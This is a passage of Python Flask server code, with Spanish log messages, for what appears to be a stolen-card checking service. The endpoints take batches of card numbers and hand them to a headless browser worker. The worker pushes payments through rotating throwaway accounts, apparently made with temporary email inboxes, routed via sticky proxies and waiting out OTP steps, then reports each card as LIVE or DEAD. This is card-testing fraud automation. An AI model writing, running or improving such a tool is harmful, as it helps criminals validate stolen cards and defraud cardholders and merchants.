        all_accs = account_store.list_accounts()
        forced = 0
        for acc in all_accs:
            email = acc.get('email')
            if email and acc.get('status') != 'ready':
                if account_store.force_ready(email):
                    forced += 1
        return jsonify({'success': True, 'forced': forced, 'stats': account_store.stats()})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 500


@app.route('/api/warm-session', methods=['POST'])
def warm_session_endpoint():
    if not _check_lock.acquire(blocking=False):
        return jsonify({'success': False, 'status': 'BUSY'}), 429
    try:
        result = _submit_to_worker(_w_warm_session, timeout=600)
        if not result.get('success') and result.get('status') == 'NO_ACCOUNTS':
            return jsonify(result), 503
        return jsonify(result)
    except Exception as e:
        return jsonify({'success': False, 'status': 'ERROR', 'reason': str(e)[:120]}), 500
    finally:
        _check_lock.release()


@app.route('/api/check-card', methods=['POST'])
def check_card():
    data = request.json or {}
    card = (data.get('card') or '').strip()
    cards_body = data.get('cards')
    force_end = bool(data.get('end_session', False))

    if isinstance(cards_body, list) and cards_body:
        cards_to_process = [str(c).strip() for c in cards_body if c]
    elif card and '|' in card:
        cards_to_process = [card]
    elif cards_body == [] or (not card and not cards_body):
        cards_to_process = []
    else:
        cards_to_process = list(CARD_INPUTS)

    if force_end or not cards_to_process:
        try:
            _submit_to_worker(_w_end_session, timeout=60)
        except Exception:
            pass
        return jsonify({
            'success': True, 'status': 'SESSION_CLOSED',
            'session_active': False, 'card_results': [],
        })

    if not _check_lock.acquire(blocking=False):
        resp = jsonify({
            'success': False, 'status': 'BUSY',
            'message': 'Ya hay verificación en progreso.',
        })
        resp.headers['Retry-After'] = '60'
        return resp, 429

    try:
        try:
            wr = _submit_to_worker(_w_process_payment, cards_to_process, timeout=180)
        except TimeoutError as e:
            logger.error(f"❌ Worker timeout en check-card: {e}")
            _kill_orphan_chromium(reason="check_card_timeout")
            try:
                _worker_state.update({
                    'checker': None, 'playwright': None, 'browser': None,
                    'context': None, 'page': None, 'account_email': None,
                    'account_password': None, 'email_id': None,
                    'mailtm_password': None,
                    'created_at': None, 'last_used_at': None,
                })
            except Exception:
                pass
            return jsonify({
                'success': False, 'status': 'WORKER_TIMEOUT',
                'reason': 'worker_timeout',
                'message': 'El worker tardó demasiado, reintenta en unos segundos',
            }), 504
        except Exception as e:
            logger.error(f"❌ [check-card] worker error: {e}")
            return jsonify({
                'success': False, 'status': 'ERROR',
                'reason': f'exception: {str(e)[:100]}',
                'response': {},
            }), 500

        if wr.get('no_accounts'):
            resp = jsonify({
                'success': False, 'status': 'NO_ACCOUNTS',
                'message': 'No hay cuentas ready.',
                'stats': wr.get('stats', {}),
            })
            resp.headers['Retry-After'] = '60'
            return resp, 503

        if not wr.get('ok'):
            return jsonify({
                'success': False, 'status': 'ERROR',
                'reason': wr.get('reason', 'unknown'),
                'response': {
                    'screenshot': wr.get('screenshot'),
                    'screenshot_reason': wr.get('screenshot_reason'),
                    'screenshot_card': wr.get('screenshot_card'),
                },
            }), 500

        card_results = wr['card_results']
        close_reason = wr['close_reason']
        account_email = wr['email']

        if len(card_results) == 1:
            resp_status = card_results[0]['status']
            resp_reason = card_results[0]['reason']
        elif card_results:
            determined = [r for r in card_results if r['status'] in ('LIVE', 'DEAD')]
            if determined:
                resp_status = determined[0]['status']
                resp_reason = determined[0]['reason']
            else:
                resp_status = card_results[0]['status']
                resp_reason = card_results[0]['reason']
        else:
            resp_status = 'ERROR'
            resp_reason = close_reason or 'no_results'

        unprocessed = len(cards_to_process) - len(card_results)
        return jsonify({
            'success': resp_status in ('LIVE', 'DEAD'),
            'status': resp_status,
            'reason': resp_reason,
            'message': f'{len(card_results)}/{len(cards_to_process)} procesada(s) en {account_email}',
            'email': account_email,
            'card_results': card_results,
            'session_active': _worker_state['page'] is not None,
            'session_closed': close_reason is not None,
            'session_close_reason': close_reason,
            'processed_count': len(card_results),
            'total_count': len(cards_to_process),
            'unprocessed_count': unprocessed,
            'response': {
                'screenshot': wr.get('screenshot'),
                'screenshot_reason': wr.get('screenshot_reason'),
                'screenshot_card': wr.get('screenshot_card'),
            },
        })

    except Exception as e:
        logger.error(f"❌ [check-card] {e}")
        return jsonify({
            'success': False, 'status': 'ERROR',
            'reason': f'exception: {str(e)[:100]}',
        }), 500
    finally:
        _check_lock.release()


# ================================================================
# BOOT
# ================================================================
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    logger.info("=" * 70)
    logger.info("🔍 v7.8 — FIX SUBMIT (url_at_submit pre-click, 5 estrategias, blur en fill)")
    logger.info(f"   HEADLESS: {HEADLESS}")
    logger.info(f"   DEBUG_SCREENSHOTS: {ENABLE_DEBUG_SCREENSHOTS} → {DEBUG_SCREENSHOTS_DIR}")
    logger.info(f"   MAX_CONSECUTIVE_TEMP_ERRORS: {MAX_CONSECUTIVE_TEMP_ERRORS}")
    logger.info(f"   OTP_WAIT: {OTP_WAIT}s | POST_OTP_REDIRECT_WAIT: {POST_OTP_REDIRECT_WAIT}s")
    logger.info(
        f"   PROXY: {'✅ ' + PROXY_HOST + ':' + PROXY_PORT if PROXY_ENABLED else '❌'}"
        f"{' (sticky ' + str(PROXY_SESSION_LIFE_MIN) + 'min)' if PROXY_SESSION_LIFE_MIN > 0 else ''}"
    )
    logger.info("=" * 70)

    try:
        recovered = account_store.recover_stale_in_use(minutes=0)
        if recovered:
            logger.warning(f"🔄 Liberadas {recovered} cuentas in_use")
    except Exception:
        pass

    _force_all_ready_on_boot()
    _ensure_worker()
    logger.info(f"📊 Stats: {account_store.stats()}")
    logger.info(f"🚀 v7.8 puerto {port}")
    app.run(host='0.0.0.0', port=port, threaded=True)